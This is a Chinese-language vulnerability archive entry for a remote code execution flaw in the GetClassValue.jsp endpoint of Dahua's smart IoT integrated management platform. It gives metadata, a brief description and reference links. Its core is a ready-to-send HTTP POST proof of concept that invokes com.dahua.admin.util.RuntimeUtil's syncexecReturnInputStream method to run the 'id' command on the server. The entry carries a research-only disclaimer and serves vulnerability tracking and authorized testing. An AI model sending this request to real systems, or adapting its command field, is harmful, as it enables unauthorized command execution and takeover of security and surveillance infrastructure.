---
title: 大华智能物联综合管理平台 GetClassValue 远程代码执行漏洞
cve: ''
severity: 严重
type: 远程代码执行
vendor: 大华
product: 大华智能物联综合管理平台
published: '2025-01-03'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/fe6abf4c-2726-4263-a0ba-639f476c1670
biupoc_url: https://poc.biu.life/ti/D4JyG5JDrL-9UEG0OyLd_6OgqmOUh2hIEytBZLxg0sCg6iFerJEedV8Bz93st-1obsDwTP54vYeokbrHLL9ien_p1HY2YqxOELXlz3yB43CpNR4IXbcM7qR2Rso9uLEuUj_uow-C
references:
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E5%A4%A7%E5%8D%8E/%E5%A4%A7%E5%8D%8E%E6%99%BA%E8%83%BD%E7%89%A9%E8%81%94%E7%BB%BC%E5%90%88%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0GetClassValue.jsp%E8%BF%9C%E7%A8%8B%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://inc.xmu.edu.cn/info/1041/8321.htm
- https://bbs.chaitin.cn/topic/3228
- https://github.com/tongshuang2022/dahua_GetClassValue_rce
- https://pentest-tools.com/vulnerabilities-exploits/dahua-getclassvalue-remote-code-execution_27295
- https://cnvd.org.cn/flaw/show/CNVD-2025-00420
- https://zhuanlan.zhihu.com/p/16825800553
- https://comate.baidu.com/zh/page/d52usn0ek14
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/dahua/dahua-icc-getclassvalue-rce.yaml
---

# 大华智能物联综合管理平台 GetClassValue 远程代码执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/D4JyG5JDrL-9UEG0OyLd_6OgqmOUh2hIEytBZLxg0sCg6iFerJEedV8Bz93st-1obsDwTP54vYeokbrHLL9ien_p1HY2YqxOELXlz3yB43CpNR4IXbcM7qR2Rso9uLEuUj_uow-C) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：远程代码执行
- **影响产品**：大华智能物联综合管理平台
- **收录日期**：2025-01-03
- **PoC 状态**：Public

## 描述

该漏洞与平台中某个类加载与方法调用的缺陷有关。接口允许通过外部请求动态传入待加载的类名、待执行的方法及相关参数，由于缺乏严格的安全校验和访问控制，攻击者得以在特定条件下执行任意命令。此过程可将执行结果回显到响应中，使攻击者可以验证并利用该漏洞，最终导致远程代码执行。

## PoC

```http
POST /evo-apigw/admin/API/Developer/GetClassValue.jsp HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:133.0) Gecko/20100101 Firefox/133.0
Content-Type: application/json
 
{
    "data": {
        "clazzName": "com.dahua.admin.util.RuntimeUtil",
        "methodName": "syncexecReturnInputStream",
        "fieldName": ["id"]
    }
}
```

独立文件：[`pocs/2025/2025_大华智能物联综合管理平台-getclassvalue-远程代码执行漏洞.http`](../../pocs/2025/2025_大华智能物联综合管理平台-getclassvalue-远程代码执行漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/fe6abf4c-2726-4263-a0ba-639f476c1670
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E5%A4%A7%E5%8D%8E/%E5%A4%A7%E5%8D%8E%E6%99%BA%E8%83%BD%E7%89%A9%E8%81%94%E7%BB%BC%E5%90%88%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0GetClassValue.jsp%E8%BF%9C%E7%A8%8B%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://inc.xmu.edu.cn/info/1041/8321.htm
- https://bbs.chaitin.cn/topic/3228
- https://github.com/tongshuang2022/dahua_GetClassValue_rce
- https://pentest-tools.com/vulnerabilities-exploits/dahua-getclassvalue-remote-code-execution_27295
- https://cnvd.org.cn/flaw/show/CNVD-2025-00420
- https://zhuanlan.zhihu.com/p/16825800553
- https://comate.baidu.com/zh/page/d52usn0ek14
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/dahua/dahua-icc-getclassvalue-rce.yaml
